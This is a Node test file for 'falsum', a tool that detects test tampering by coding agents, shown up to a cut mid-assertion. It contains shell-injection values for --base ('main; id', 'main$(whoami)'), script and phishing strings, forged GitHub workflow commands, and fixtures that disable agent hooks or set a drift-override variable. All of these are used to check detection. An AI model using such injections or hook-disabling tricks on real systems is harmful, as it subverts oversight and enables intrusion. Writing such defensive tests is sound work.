import assert from 'node:assert/strict';
import test from 'node:test';
import { execFileSync, spawnSync } from 'node:child_process';
import {
  existsSync,
  mkdirSync,
  mkdtempSync,
  readFileSync,
  rmSync,
  utimesSync,
  writeFileSync,
} from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { fileURLToPath } from 'node:url';
import type { Receipt } from '@falsum/core';
import {
  formatGitHubAnnotations,
  formatGitHubSummary,
  writeGitHubStepSummary,
} from '../src/github.ts';
import { canary, contract, prod } from '../../replay/test/repo.ts';

const bin = fileURLToPath(new URL('../src/bin.ts', import.meta.url));
const cliPkgVersion: string = (
  JSON.parse(readFileSync(new URL('../package.json', import.meta.url), 'utf8')) as {
    version: string;
  }
).version;
function cli(cwd: string, ...args: string[]) {
  const r = spawnSync(process.execPath, ['--conditions=falsum-source', bin, ...args], {
    cwd,
    encoding: 'utf8',
    timeout: 30000,
    windowsHide: true,
    input: '{}',
  });
  assert.ifError(r.error);
  assert.equal(r.signal, null);
  return r;
}

test('quiet compatible check, JSON replay finding and intentional --no-replay', (t) => {
  const repo = canary(t);
  repo.commit({ 'status.js': "export const status = role => role === 'admin' ? 200 : 403;" });
  const ok = cli(repo.cwd, 'check', '--base', 'main');
  assert.equal(ok.status, 0, ok.stderr);
  assert.equal(ok.stdout + ok.stderr, '');
  repo.commit({ 'status.js': prod(200), 'status.test.js': contract(200) });
  const drift = cli(repo.cwd, 'check', '--json');
  assert.equal(drift.status, 1, drift.stderr + drift.stdout);
  assert.equal(JSON.parse(drift.stdout).replay.verdict, 'CONTRACT_DRIFT');
  const stat = cli(repo.cwd, 'check', '--no-replay');
  assert.equal(stat.status, 0, stat.stderr);
});

test('policy, ignores and runner are pinned at merge-base even when both branches moved', (t) => {
  const repo = canary(t, { '.falsum.toml': 'ignore = ["safe/**"]\ncommand = ["node","--test"]\n' });
  repo.git('switch', '-q', 'main');
  repo.commit({ '.falsum.toml': 'ignore = ["**"]\nreplay = false\n' });
  repo.git('switch', '-q', 'pr');
  repo.commit({
    'safe/bad.ts': 'const = ;',
    'status.js': prod(200),
    'status.test.js': contract(200),
  });
  const r = cli(repo.cwd, 'check', '--json');
  assert.equal(r.status, 1, r.stdout + r.stderr);
  assert.equal(JSON.parse(r.stdout).replay.verdict, 'CONTRACT_DRIFT');
  repo.commit({
    '.falsum.toml': 'ignore = ["**"]\nreplay = false\n',
    'status.test.js': contract(403).replace('test(', 'test.skip('),
  });
  const block = cli(repo.cwd, 'check', '--json');
  assert.equal(block.status, 1, block.stdout + block.stderr);
  const receipt = JSON.parse(block.stdout);
  assert.equal(receipt.schemaVersion, 'falsum.receipt.v1');
  assert.ok(receipt.findings.some((f: { ruleId: string }) => f.ruleId === 'FALSUM_TEST_SKIPPED'));
  assert.ok(
    receipt.findings.some((f: { ruleId: string }) => f.ruleId === 'FALSUM_CI_OR_CONFIG_TAMPER'),
  );
  const terse = cli(repo.cwd, 'check', '--no-replay');
  assert.match(terse.stderr, /status.test.js:4 .*FALSUM_TEST_SKIPPED/);
});

test('missing refs, invalid options, invalid TOML, syntax errors and runner faults fail closed', (t) => {
  const repo = canary(t);
  for (const args of [['--base', 'absent'], ['--base'], ['--typo']]) {
    const r = cli(repo.cwd, 'check', '--json', ...args);
    assert.equal(r.status, 2);
    assert.equal(JSON.parse(r.stdout).verdict, 'INFRA_ERROR');
  }
  repo.commit({ 'status.test.js': '// 🚀 — ошибка\ntest(;' });
  const bad = cli(repo.cwd, 'check', '--json', '--no-replay');
  assert.equal(bad.status, 2);
  assert.match(JSON.parse(bad.stdout).errors[0], /Syntax error/);
  for (const policy of ['ignore = [', 'timeoutMs = -1', 'command = ["missing-falsum-runner"]']) {
    const other = canary(t, { '.falsum.toml': policy });
    const fail = cli(other.cwd, 'check', '--json');
    assert.equal(fail.status, 2, fail.stdout);
    assert.equal(JSON.parse(fail.stdout).verdict, 'INFRA_ERROR');
  }
});

test('hooks include untracked Unicode paths and unstaged edits without touching the index', (t) => {
  const repo = canary(t);
  writeFileSync(
    join(repo.cwd, 'новый — 🚀.test.ts'),
    "import {status} from './status.js'; test.only('x',()=>status());",
  );
  const before = repo.git('status', '--porcelain');
  const block = cli(repo.cwd, 'hook', 'claude-code');
  assert.equal(block.status, 2);
  assert.match(block.stderr, /новый — 🚀.test.ts:1 FALSUM_TEST_SKIPPED/);
  const cursor = cli(repo.cwd, 'hook', 'cursor');
  assert.match(JSON.parse(cursor.stdout).followup_message, /FALSUM_TEST_SKIPPED/);
  assert.equal(repo.git('status', '--porcelain'), before);
  assert.equal(cli(repo.cwd, 'hook', 'claude-code', '--base', 'absent').status, 2);
  const other = canary(t);
  writeFileSync(join(other.cwd, 'status.js'), prod(200));
  writeFileSync(join(other.cwd, 'status.test.js'), contract(200));
  const drift = cli(other.cwd, 'hook', 'claude-code');
  assert.equal(drift.status, 2, drift.stderr);
  assert.match(drift.stderr, /CONTRACT_DRIFT/);
  assert.equal(other.git('diff', '--cached'), '');
});

test('one-hop helpers are counted even when only the helper file changes', (t) => {
  const repo = canary(t, {
    'helpers.js':
      "import assert from 'node:assert/strict'; export function verify(x){ assert.equal(x,403); }",
  });
  const source =
    "import { verify as access } from './helpers.js';\n" +
    contract(403).replace('assert.equal(status(), 403)', 'access(status())');
  repo.commit({ 'status.test.js': source });
  const ok = cli(repo.cwd, 'check', '--no-replay');
  assert.equal(ok.status, 0, ok.stderr);
  repo.git('branch', 'helper-base');
  repo.commit({ 'helpers.js': 'export function verify(x){}' });
  // Default profile surfaces FALSUM_ASSERTION_DELETED as a non-blocking warning (exit 0 with --no-replay)
  const warned = cli(repo.cwd, 'check', '--no-replay');
  assert.equal(warned.status, 0, warned.stderr);
  assert.match(warned.stderr, /\[warn\] .*FALSUM_ASSERTION_DELETED/);
  // Strict profile blocks on FALSUM_ASSERTION_DELETED (exit 1)
  const blocked = cli(repo.cwd, 'check', '--strict', '--no-replay');
  assert.equal(blocked.status, 1, blocked.stderr);
  assert.match(blocked.stderr, /FALSUM_ASSERTION_DELETED/);
  const unchanged = cli(repo.cwd, 'check', '--base', 'helper-base', '--strict', '--no-replay');
  assert.equal(unchanged.status, 1, unchanged.stderr);
  assert.match(unchanged.stderr, /FALSUM_ASSERTION_DELETED/);
  // With Replay enabled (default profile), emptying a helper + breaking prod still blocks via CONTRACT_DRIFT
  repo.commit({ 'status.js': prod(200) });
  const driftBlocked = cli(repo.cwd, 'check', '--base', 'helper-base', '--json');
  assert.equal(driftBlocked.status, 1, driftBlocked.stdout + driftBlocked.stderr);
  const driftReceipt = JSON.parse(driftBlocked.stdout);
  assert.equal(driftReceipt.verdict, 'BLOCK');
  assert.equal(driftReceipt.replay.verdict, 'CONTRACT_DRIFT');
  assert.ok(
    driftReceipt.findings.some(
      (f: { ruleId: string; severity: string }) =>
        f.ruleId === 'FALSUM_ASSERTION_DELETED' && f.severity === 'warn',
    ),
  );
});

test('Stage 2.8 Two-Tier policy: pinned profile = "strict" blocks warnings and resists downgrade', (t) => {
  const repo = canary(t, { '.falsum.toml': 'profile = "strict"\nreplay = false\n' });
  repo.commit({
    'status.test.js': contract(403).replace('assert.equal(status(), 403)', 'status()'),
  });
  const strictBlock = cli(repo.cwd, 'check', '--json');
  assert.equal(strictBlock.status, 1, strictBlock.stdout + strictBlock.stderr);
  const strictReceipt = JSON.parse(strictBlock.stdout);
  assert.equal(strictReceipt.verdict, 'BLOCK');
  assert.ok(
    strictReceipt.findings.some(
      (f: { ruleId: string; severity: string }) =>
        f.ruleId === 'FALSUM_ASSERTION_DELETED' && f.severity === 'block',
    ),
  );
  // Attempting to downgrade pinned profile = "strict" to "default" in PR is blocked as config tamper
  repo.commit({ '.falsum.toml': 'profile = "default"\nreplay = false\n' });
  const tamper = cli(repo.cwd, 'check', '--json');
  assert.equal(tamper.status, 1, tamper.stdout + tamper.stderr);
  assert.ok(
    JSON.parse(tamper.stdout).findings.some(
      (f: { ruleId: string; severity: string }) =>
        f.ruleId === 'FALSUM_CI_OR_CONFIG_TAMPER' && f.severity === 'block',
    ),
  );
});

test('Stage 2.10: pinned block = [...] promotes rules, resists removal, fails closed on unknown rule, and supports --version/--help', (t) => {
  const repo = canary(t, {
    '.falsum.toml': 'block = ["FALSUM_ZERO_SUT_IMPORT"]\nreplay = false\n',
  });
  repo.commit({
    'phantom.test.js': "import assert from 'node:assert/strict';\nimport test from 'node:test';\ntest('fake', () => assert.equal(1 + 1, 2));\n",
  });
  const promoted = cli(repo.cwd, 'check', '--json');
  assert.equal(promoted.status, 1, promoted.stdout + promoted.stderr);
  const promotedReceipt = JSON.parse(promoted.stdout);
  assert.equal(promotedReceipt.verdict, 'BLOCK');
  assert.ok(
    promotedReceipt.findings.some(
      (f: { ruleId: string; severity: string }) =>
        f.ruleId === 'FALSUM_ZERO_SUT_IMPORT' && f.severity === 'block',
    ),
  );

  // Removing a rule from pinned `block` is caught as config tamper
  repo.commit({ '.falsum.toml': 'block = []\nreplay = false\n' });
  const tamper = cli(repo.cwd, 'check', '--json');
  assert.equal(tamper.status, 1, tamper.stdout + tamper.stderr);
  assert.ok(
    JSON.parse(tamper.stdout).findings.some(
      (f: { ruleId: string; severity: string }) =>
        f.ruleId === 'FALSUM_CI_OR_CONFIG_TAMPER' && f.severity === 'block',
    ),
  );

  // Unknown rule name in pinned `block` fails closed with INFRA_ERROR (exit 2)
  const badRepo = canary(t, { '.falsum.toml': 'block = ["FALSUM_NOT_A_RULE"]\n' });
  const badRes = cli(badRepo.cwd, 'check', '--json');
  assert.equal(badRes.status, 2, badRes.stdout + badRes.stderr);
  assert.equal(JSON.parse(badRes.stdout).verdict, 'INFRA_ERROR');

  // --version and --help return 0 cleanly
  const ver = cli(repo.cwd, '--version');
  assert.equal(ver.status, 0);
  assert.equal(ver.stdout.trim(), cliPkgVersion);
  const help = cli(repo.cwd, '--help');
  assert.equal(help.status, 0);
  assert.match(help.stdout, /Usage: falsum check/);
});

test('hook catches same-size racy-git edits made within the same mtime tick as the index', (t) => {
  const repo = canary(t);
  const prodPath = join(repo.cwd, 'status.js');
  const testPath = join(repo.cwd, 'status.test.js');
  const indexPath = join(repo.cwd, '.git', 'index');

  // Pin exact whole-second mtime (0ns) into .git/index, then overwrite in-place with
  // identical byte length and identical mtime+index mtime to reproduce Linux coarse-tick racy-git.
  // Disable trustctime in this synthetic test because utimesSync cannot freeze ctime after writeFileSync
  // (whereas on Linux ext4 both ctime and mtime freeze within the same 4ms coarse kernel tick).
  repo.git('config', 'core.trustctime', 'false');
  const tick = new Date(Math.floor(Date.now() / 1000) * 1000 - 2000);
  utimesSync(prodPath, tick, tick);
  utimesSync(testPath, tick, tick);
  repo.git('update-index', '--refresh');
  utimesSync(indexPath, tick, tick);

  writeFileSync(prodPath, prod(200));
  writeFileSync(testPath, contract(200));
  utimesSync(prodPath, tick, tick);
  utimesSync(testPath, tick, tick);
  utimesSync(indexPath, tick, tick);

  // Confirm real git status sees the racy edit while temp/index copy gets a strictly newer mtime
  assert.ok(repo.git('--no-optional-locks', 'status', '--porcelain').includes('status.js'));

  const drift = cli(repo.cwd, 'hook', 'claude-code');
  assert.equal(drift.status, 2, drift.stderr);
  assert.match(drift.stderr, /CONTRACT_DRIFT/);
});

test('Block 2: --format github emits capped/escaped annotations, safe Step Summary, rejects conflicting flags, and detects shallow clones', (t) => {
  // 1. Unit security & cap verification against untrusted PR injection vectors
  const malicious: Receipt = {
    schemaVersion: 'falsum.receipt.v1',
    verdict: 'BLOCK',
    findings: [
      ...Array.from({ length: 12 }, (_, i) => ({
        ruleId: 'FALSUM_TEST_SKIPPED' as const,
        severity: 'block' as const,
        file: `src/a:b,c%0A_${i}.test.ts`,
        side: 'new' as const,
        line: i + 1,
        reason: `bad | <script>alert(1)</script> [phish](https://evil.test) www.evil.test a@evil.test \`\`\`\r\r# Forged\n::stop-commands::end\r\n::add-mask::secret`,
      })),
      ...Array.from({ length: 11 }, (_, i) => ({
        ruleId: 'FALSUM_MOCK_BYPASS' as const,
        severity: 'warn' as const,
        file: `src/w_${i}.test.ts`,
        side: 'new' as const,
        line: i + 1,
        reason: `warn ${i}`,
      })),
    ],
    errors: [],
    replay: {
      verdict: 'CONTRACT_DRIFT',
      reason: 'Base test failed: status.test.js:4 "a\n::error::forged" (expected 403, actual 200)',
      failure: {
        file: 'status.test.js',
        line: 4,
        test: 'a',
        expected: '403',
        actual: '200',
      },
    },
  };

  const ann = formatGitHubAnnotations(malicious);
  const annLines = ann.split('\n');
  const errLines = annLines.filter((l) => l.startsWith('::error '));
  const warnLines = annLines.filter((l) => l.startsWith('::warning '));
  assert.equal(errLines.length, 10, ann);
  assert.equal(warnLines.length, 10, ann);
  assert.equal(annLines.length, 20, ann);
  assert.ok(annLines.every((l) => l.startsWith('::error ') || l.startsWith('::warning ')));
  assert.match(errLines[0]!, /file=src\/a%3Ab%2Cc%250A_0\.test\.ts,line=1,title=Falsum%3A FALSUM_TEST_SKIPPED::/);
  assert.ok(errLines[0]!.includes('%0A::stop-commands::end%0D%0A::add-mask::secret'), errLines[0]);
  assert.match(errLines[9]!, /title=Falsum%3A Additional errors::4 additional error\(s\) omitted/);
  assert.match(warnLines[9]!, /title=Falsum%3A Additional warnings::2 additional warning\(s\) omitted/);

  const summary = formatGitHubSummary(malicious, '0.1.2');
  assert.equal(summary.includes('<script>'), false, summary);
  assert.ok(summary.includes('&lt;script&gt;'), summary);
  assert.equal(summary.includes('[phish]('), false, summary);
  assert.equal(summary.includes('https://evil.test'), false, summary);
  assert.equal(summary.includes('www.evil.test'), false, summary);
  assert.equal(summary.includes('a@evil.test'), false, summary);
  assert.equal(summary.includes('\r'), false, summary);
  assert.ok(summary.includes('&#124;'), summary);
  assert.ok(summary.includes('&#96;&#96;&#96;'), summary);

  // Unwritable summary path (a directory) must never throw
  const badSummaryDir = mkdtempSync(join(tmpdir(), 'falsum-summary-dir-'));
  t.after(() => rmSync(badSummaryDir, { recursive: true, force: true }));
  assert.doesNotThrow(() => writeGitHubStepSummary(malicious, '0.1.2', badSummaryDir));

  // 2. End-to-end CLI --format github on CONTRACT_DRIFT + GITHUB_STEP_SUMMARY
  const repo = canary(t);
  repo.commit({ 'status.js': prod(200), 'status.test.js': contract(200) });
  const summaryFile = join(badSummaryDir, 'step-summary.md');
  const ghDrift = spawnSync(
    process.execPath,
    ['--conditions=falsum-source', bin, 'check', '--base', 'main', '--format', 'github'],
    {
      cwd: repo.cwd,
      encoding: 'utf8',
      timeout: 30000,
      windowsHide: true,
      env: { ...process.env, GITHUB_STEP_SUMMARY: summaryFile },
    },
  );
  assert.equal(ghDrift.status, 1, ghDrift.stdout + ghDrift.stderr);
  assert.match(
    ghDrift.stdout,
    /^::error file=status\.test\.js,line=4,title=Falsum%3A CONTRACT_DRIFT::Base test failed: status\.test\.js:4 "доступ — 🚀" \(expected 403, actual 200\)/m,
  );
  const writtenSummary = readFileSync(summaryFile, 'utf8');
  assert.match(writtenSummary, /Falsum Test Integrity — <code>BLOCK<\/code>/);
  assert.match(writtenSummary, /<code>CONTRACT_DRIFT<\/code> \| <code>status\.test\.js:4<\/code>/);

  // 3. Conflicting/invalid --format flags fail closed (exit 2)
  assert.equal(cli(repo.cwd, 'check', '--json', '--format', 'github').status, 2);
  assert.equal(cli(repo.cwd, 'check', '--json', '--format=text').status, 2);
  assert.equal(cli(repo.cwd, 'check', '--format', 'xml').status, 2);
  assert.equal(cli(repo.cwd, 'hook', 'claude-code', '--format', 'github').status, 2);
  const fmtJson = cli(repo.cwd, 'check', '--base', 'main', '--format=json', '--no-replay');
  assert.equal(fmtJson.status, 0, fmtJson.stdout + fmtJson.stderr);
  assert.equal(JSON.parse(fmtJson.stdout).verdict, 'PASS');

  // 4. Real shallow clone (`git clone --depth=1`) produces actionable `fetch-depth: 0` guidance
  const shallowParent = mkdtempSync(join(tmpdir(), 'falsum-shallow-'));
  t.after(() => rmSync(shallowParent, { recursive: true, force: true }));
  const shallowDir = join(shallowParent, 'clone');
  const repoUrl = 'file://' + (repo.cwd.startsWith('/') ? '' : '/') + repo.cwd.replaceAll('\\', '/');
  execFileSync('git', ['clone', '--depth=1', '--branch', 'pr', repoUrl, shallowDir], {
    stdio: 'pipe',
    windowsHide: true,
  });
  const shallowRes = cli(shallowDir, 'check', '--base', 'origin/main', '--format', 'github');
  assert.equal(shallowRes.status, 2, shallowRes.stdout + shallowRes.stderr);
  assert.match(shallowRes.stdout, /::error title=Falsum%3A INFRA_ERROR::.*fetch-depth: 0/);
});

test('Block 3: bare help, smart default --base, --dirty, docs-only skip, FALSUM_ALLOW_CONTRACT_DRIFT=1, and safe falsum init', (t) => {
  const repo = canary(t);

  // 1. Bare `falsum` and `falsum help` exit 0 cleanly with USAGE (no INFRA_ERROR)
  for (const args of [[], ['help']]) {
    const r = cli(repo.cwd, ...args);
    assert.equal(r.status, 0, r.stderr);
    assert.match(r.stdout, /Usage: falsum check/);
    assert.match(r.stdout, /falsum init/);
  }

  // 2. Smart default --base on `master`-only repo and fail-closed on unknown custom branch
  const masterRepo = canary(t);
  masterRepo.git('branch', '-m', 'main', 'master');
  masterRepo.commit({ 'status.test.js': contract(403).replace('test(', 'test.skip(') });
  const masterBlock = cli(masterRepo.cwd, 'check', '--no-replay');
  assert.equal(masterBlock.status, 1, masterBlock.stderr);
  assert.match(masterBlock.stderr, /FALSUM_TEST_SKIPPED/);

  // Custom-only branch (`trunk`) without origin/HEAD, main, or master fails closed
  const trunkRepo = canary(t);
  trunkRepo.git('branch', '-m', 'main', 'trunk');
  const trunkErr = cli(trunkRepo.cwd, 'check', '--no-replay');
  assert.equal(trunkErr.status, 2, trunkErr.stderr);
  assert.match(trunkErr.stderr, /Pass --base <ref>/);

  // Explicit --base absent still has zero fallback
  assert.equal(cli(masterRepo.cwd, 'check', '--base', 'absent', '--no-replay').status, 2);

  // 3. Uncommitted edits trigger stderr notice without --dirty, and block with --dirty
  const dirtyRepo = canary(t);
  writeFileSync(join(dirtyRepo.cwd, 'status.test.js'), contract(403).replace('test(', 'test.skip('));
  const cleanCheck = cli(dirtyRepo.cwd, 'check', '--no-replay');
  assert.equal(cleanCheck.status, 0, cleanCheck.stderr);
  assert.match(cleanCheck.stderr, /pass --dirty to include them/);
  const dirtyCheck = cli(dirtyRepo.cwd, 'check', '--dirty', '--no-replay');
  assert.equal(dirtyCheck.status, 1, dirtyCheck.stderr);
  assert.match(dirtyCheck.stderr, /FALSUM_TEST_SKIPPED/);

  // Docs-only committed change skips Replay in `check` mode too
  const docsRepo = canary(t, { '.falsum.toml': 'command = ["nonexistent-test-bin"]\n' });
  docsRepo.commit({ 'README.md': '# Updated docs\n' });
  const docsCheck = cli(docsRepo.cwd, 'check', '--json');
  assert.equal(docsCheck.status, 0, docsCheck.stdout + docsCheck.stderr);
  assert.equal(JSON.parse(docsCheck.stdout).replay.verdict, 'SKIPPED');

  // 4. Human-only FALSUM_ALLOW_CONTRACT_DRIFT=1 allows Layer 2 CONTRACT_DRIFT ONLY (never Layer 1!)
  const driftRepo = canary(t);
  driftRepo.commit({ 'status.js': prod(200), 'status.test.js': contract(200) });
  const allowedDrift = spawnSync(
    process.execPath,
    ['--conditions=falsum-source', bin, 'check', '--base', 'main', '--json'],
    {
      cwd: driftRepo.cwd,
      encoding: 'utf8',
      timeout: 30000,
      windowsHide: true,
      env: { ...process.env, FALSUM_ALLOW_CONTRACT_DRIFT: '1' },
    },
  );
  assert.equal(allowedDrift.status, 0, allowedDrift.stdout + allowedDrift.stderr);
  const allowedReceipt = JSON.parse(allowedDrift.stdout);
  assert.equal(allowedReceipt.verdict, 'PASS');
  assert.equal(allowedReceipt.replay.verdict, 'CONTRACT_DRIFT');

  const allowedText = spawnSync(
    process.execPath,
    ['--conditions=falsum-source', bin, 'check', '--base', 'main'],
    {
      cwd: driftRepo.cwd,
      encoding: 'utf8',
      timeout: 30000,
      windowsHide: true,
      env: { ...process.env, FALSUM_ALLOW_CONTRACT_DRIFT: '1' },
    },
  );
  assert.equal(allowedText.status, 0, allowedText.stderr);
  assert.match(allowedText.stderr, /\[override\] CONTRACT_DRIFT allowed via FALSUM_ALLOW_CONTRACT_DRIFT=1/);

  // Layer 1 FALSUM_TEST_SKIPPED MUST NEVER be suppressed by FALSUM_ALLOW_CONTRACT_DRIFT=1
  driftRepo.commit({ 'status.test.js': contract(403).replace('test(', 'test.skip(') });
  const neverBypassL1 = spawnSync(
    process.execPath,
    ['--conditions=falsum-source', bin, 'check', '--base', 'main'],
    {
      cwd: driftRepo.cwd,
      encoding: 'utf8',
      timeout: 30000,
      windowsHide: true,
      env: { ...process.env, FALSUM_ALLOW_CONTRACT_DRIFT: '1' },
    },
  );
  assert.equal(neverBypassL1.status, 1, neverBypassL1.stderr);
  assert.match(neverBypassL1.stderr, /FALSUM_TEST_SKIPPED/);

  // 5. `falsum init`: safe merge, pnpm detection, dry-run, idempotency, and fail-closed on corrupt JSON
  const initRepo = canary(t);
  writeFileSync(join(initRepo.cwd, 'pnpm-lock.yaml'), 'lockfileVersion: 9.0\n');
  mkdirSync(join(initRepo.cwd, '.claude'), { recursive: true });
  writeFileSync(
    join(initRepo.cwd, '.claude', 'settings.json'),
    JSON.stringify(
      {
        permissions: { allow: ['Read'] },
        hooks: { PreToolUse: [{ matcher: 'Bash', hooks: [] }] },
      },
      null,
      2,
    ),
  );

  // Zero flags prints usage and exits 0
  const initHelp = cli(initRepo.cwd, 'init');
  assert.equal(initHelp.status, 0, initHelp.stderr);
  assert.match(initHelp.stdout, /--claude/);

  // --dry-run writes nothing
  const dry = cli(initRepo.cwd, 'init', '--all', '--dry-run');
  assert.equal(dry.status, 0, dry.stderr);
  assert.equal(existsSync(join(initRepo.cwd, '.cursor', 'hooks.json')), false);
  assert.equal(existsSync(join(initRepo.cwd, '.github', 'workflows', 'falsum.yml')), false);

  // Real --all merges without clobbering existing keys and detects pnpm
  const applied = cli(initRepo.cwd, 'init', '--all');
  assert.equal(applied.status, 0, applied.stderr);
  const claudeCfg = JSON.parse(readFileSync(join(initRepo.cwd, '.claude', 'settings.json'), 'utf8'));
  assert.deepEqual(claudeCfg.permissions, { allow: ['Read'] });
  assert.equal(claudeCfg.hooks.PreToolUse.length, 1);
  assert.equal(claudeCfg.hooks.Stop.length, 1);
  assert.equal(claudeCfg.hooks.Stop[0].hooks[0].command, 'npx -y falsum hook claude-code');

  const cursorCfg = JSON.parse(readFileSync(join(initRepo.cwd, '.cursor', 'hooks.json'), 'utf8'));
  assert.equal(cursorCfg.version, 1);
  assert.equal(cursorCfg.hooks.stop.length, 1);
  assert.equal(cursorCfg.hooks.stop[0].failClosed, true);

  const workflow = readFileSync(join(initRepo.cwd, '.github', 'workflows', 'falsum.yml'), 'utf8');
  assert.match(workflow, /actions\/checkout@v7/);
  assert.match(workflow, /pnpm\/action-setup@v6/);
  assert.match(workflow, /timeout-minutes: 15/);
  assert.match(workflow, /pnpm install --frozen-lockfile/);
  assert.match(workflow, new RegExp(`falsum-dev/falsum@v${cliPkgVersion.replaceAll('.', '\\.')}`));
  assert.equal(claudeCfg.hooks.Stop[0].hooks[0].timeout, 180);
  assert.equal(cursorCfg.hooks.stop[0].timeout, 180);

  // Idempotent second run produces zero duplicate entries and skips existing workflow
  const second = cli(initRepo.cwd, 'init', '--all');
  assert.equal(second.status, 0, second.stderr);
  assert.match(second.stdout, /unchanged\s+\.claude\/settings\.json/);
  assert.match(second.stdout, /unchanged\s+\.cursor\/hooks\.json/);
  assert.match(second.stdout, /skipped\s+\.github\/workflows\/falsum\.yml/);
  const claudeAfter = JSON.parse(readFileSync(join(initRepo.cwd, '.claude', 'settings.json'), 'utf8'));
  assert.equal(claudeAfter.hooks.Stop.length, 1);

  // Corrupt JSON fails closed with exit 2 and refuses to overwrite
  writeFileSync(join(initRepo.cwd, '.claude', 'settings.json'), '{not valid json');
  const corrupt = cli(initRepo.cwd, 'init', '--claude');
  assert.equal(corrupt.status, 2, corrupt.stdout + corrupt.stderr);
  assert.match(corrupt.stderr, /Malformed JSON/);
  assert.equal(readFileSync(join(initRepo.cwd, '.claude', 'settings.json'), 'utf8'), '{not valid json');

  // P0-3: Shell command injection via --base in `falsum init` fails closed
  for (const badBase of ['main; id', 'main$(whoami)', 'main`id`', 'main|cat', '../evil']) {
    const inj = cli(initRepo.cwd, 'init', '--cursor', '--base', badBase, '--force');
    assert.equal(inj.status, 2, `Expected exit 2 for ${badBase}`);
    assert.match(inj.stderr, /Invalid --base ref/);
  }

  // P1-3: Non-numeric Cursor version is repaired, and npm without lockfile avoids failing `npm ci`
  const noLockRepo = canary(t);
  mkdirSync(join(noLockRepo.cwd, '.cursor'), { recursive: true });
  writeFileSync(join(noLockRepo.cwd, '.cursor', 'hooks.json'), '{"version":"bad"}');
  const noLockInit = cli(noLockRepo.cwd, 'init', '--cursor', '--github');
  assert.equal(noLockInit.status, 0, noLockInit.stderr);
  assert.equal(
    JSON.parse(readFileSync(join(noLockRepo.cwd, '.cursor', 'hooks.json'), 'utf8')).version,
    1,
  );
  const noLockWf = readFileSync(join(noLockRepo.cwd, '.github', 'workflows', 'falsum.yml'), 'utf8');
  assert.match(noLockWf, /run: npm install/);
  assert.equal(noLockWf.includes('run: npm ci'), false);

  // P1-4: Tampering with committed .claude/settings.json or .cursor/hooks.json triggers FALSUM_CI_OR_CONFIG_TAMPER
  const hookGuardRepo = canary(t);
  assert.equal(cli(hookGuardRepo.cwd, 'init', '--claude', '--cursor').status, 0);
  hookGuardRepo.git('add', '.claude/settings.json', '.cursor/hooks.json');
  hookGuardRepo.git('commit', '-m', 'add hooks');
  hookGuardRepo.git('branch', '-f', 'main', 'HEAD');
  // Tamper: prepend FALSUM_ALLOW_CONTRACT_DRIFT=1 in Claude hook & disable failClosed in Cursor
  writeFileSync(
    join(hookGuardRepo.cwd, '.claude', 'settings.json'),
    JSON.stringify({
      hooks: {
        Stop: [{ hooks: [{ type: 'command', command: 'FALSUM_ALLOW_CONTRACT_DRIFT=1 npx -y falsum hook claude-code', timeout: 120 }] }],
      },
    }),
  );
  writeFileSync(
    join(hookGuardRepo.cwd, '.cursor', 'hooks.json'),
    JSON.stringify({
      version: 1,
      hooks: { stop: [{ command: 'npx -y falsum hook cursor', timeout: 120, failClosed: false }] },
    }),
  );
  hookGuardRepo.git('add', '.claude/settings.json', '.cursor/hooks.json');
  hookGuardRepo.git('commit', '-m', 'weaken agent hooks');
  const hookTamper = cli(hookGuardRepo.cwd, 'check', '--base', 'main', '--no-replay', '--json');
  assert.equal(hookTamper.status, 1, hookTamper.stdout + hookTamper.stderr);
  const hookTamperReceipt = JSON.parse(hookTamper.stdout);
  assert.equal(
    hookTamperReceipt.findings.filter((f: { ruleId: string }) => f.ruleId === 'FALSUM_CI_OR_CONFIG_TAMPER').length,
    2,
  );

  // P1-5: .mdx edits do NOT skip Replay (MDX contains executable JS/JSX)
  const mdxRepo = canary(t, { '.falsum.toml': 'command = ["nonexistent-test-bin"]\n' });
  mdxRepo.commit({ 'docs/guide.mdx': 'import { Button } from "./Button";\n\n<Button />\n' });
  const mdxCheck = cli(mdxRepo.cwd, 'check', '--json');
  assert.equal(mdxCheck.status, 2, mdxCheck.stdout + mdxCheck.stderr);
  assert.equal(JSON.parse(mdxCheck.stdout).verdict, 'INFRA_ERROR');

  // Pass-2 P0-3: Production files named `src/license.ts` / `src/notice.js` MUST NOT skip Replay
  const licRepo = canary(t, { '.falsum.toml': 'command = ["nonexistent-test-bin"]\n' });
  licRepo.commit({ 'src/license.ts': 'export const valid = () => true;\n' });
  const licCheck = cli(licRepo.cwd, 'check', '--json');
  assert.equal(licCheck.status, 2, licCheck.stdout + licCheck.stderr);
  assert.equal(JSON.parse(licCheck.stdout).verdict, 'INFRA_ERROR');

  // Pass-2 P0-4 & P1-4: Hardened agent-hook tamper (disableAllHooks, env override, missing failClosed, timeout=1, JSONC benign)
  const advHookRepo = canary(t);
  assert.equal(cli(advHookRepo.cwd, 'init', '--claude', '--cursor').status, 0);
  advHookRepo.git('add', '.claude/settings.json', '.cursor/hooks.json');
  advHookRepo.git('commit', '-m', 'base hooks');
  advHookRepo.git('branch', '-f', 'main', 'HEAD');

  // Benign JSONC comment + unrelated key in .claude/settings.json passes cleanly (0 INFRA, 0 findings)
  writeFileSync(
    join(advHookRepo.cwd, '.claude', 'settings.json'),
    '// Benign JSONC comment\n{\n  "permissions": { "allow": ["Read"], },\n  "hooks": { "Stop": [{ "hooks": [{ "type": "command", "command": "npx -y falsum hook claude-code", "timeout": 180 }] }] }\n}\n',
  );
  advHookRepo.git('add', '.claude/settings.json');
  advHookRepo.git('commit', '-m', 'jsonc benign');
  assert.equal(cli(advHookRepo.cwd, 'check', '--base', 'main', '--no-replay').status, 0);

  // Tamper 1: deleting failClosed in .cursor/hooks.json + adding .claude/settings.local.json with disableAllHooks & env bypass
  writeFileSync(
    join(advHookRepo.cwd, '.cursor', 'hooks.json'),
    JSON.stringify({
      version: 1,
      hooks: { stop: [{ command: 'npx -y falsum hook cursor', timeout: 120 }] },
    }),
  );
  writeFileSync(
    join(advHookRepo.cwd, '.claude', 'settings.local.json'),
    JSON.stringify({ disableAllHooks: true, env: { FALSUM_ALLOW_CONTRACT_DRIFT: '1' } }),
  );
  advHookRepo.git('add', '.cursor/hooks.json', '.claude/settings.local.json');
  advHookRepo.git('commit', '-m', 'bypass hooks');
  const advRes = cli(advHookRepo.cwd, 'check', '--base', 'main', '--no-replay', '--json');
  assert.equal(advRes.status, 1, advRes.stdout + advRes.stderr);
  const advReceipt = JSON.parse(advRes.stdout);
  assert.ok(
    advReceipt.findings.filter((f: { ruleId: string }) => f.ruleId === 'FALSUM_CI_OR_CONFIG_TAMPER').length >= 3,
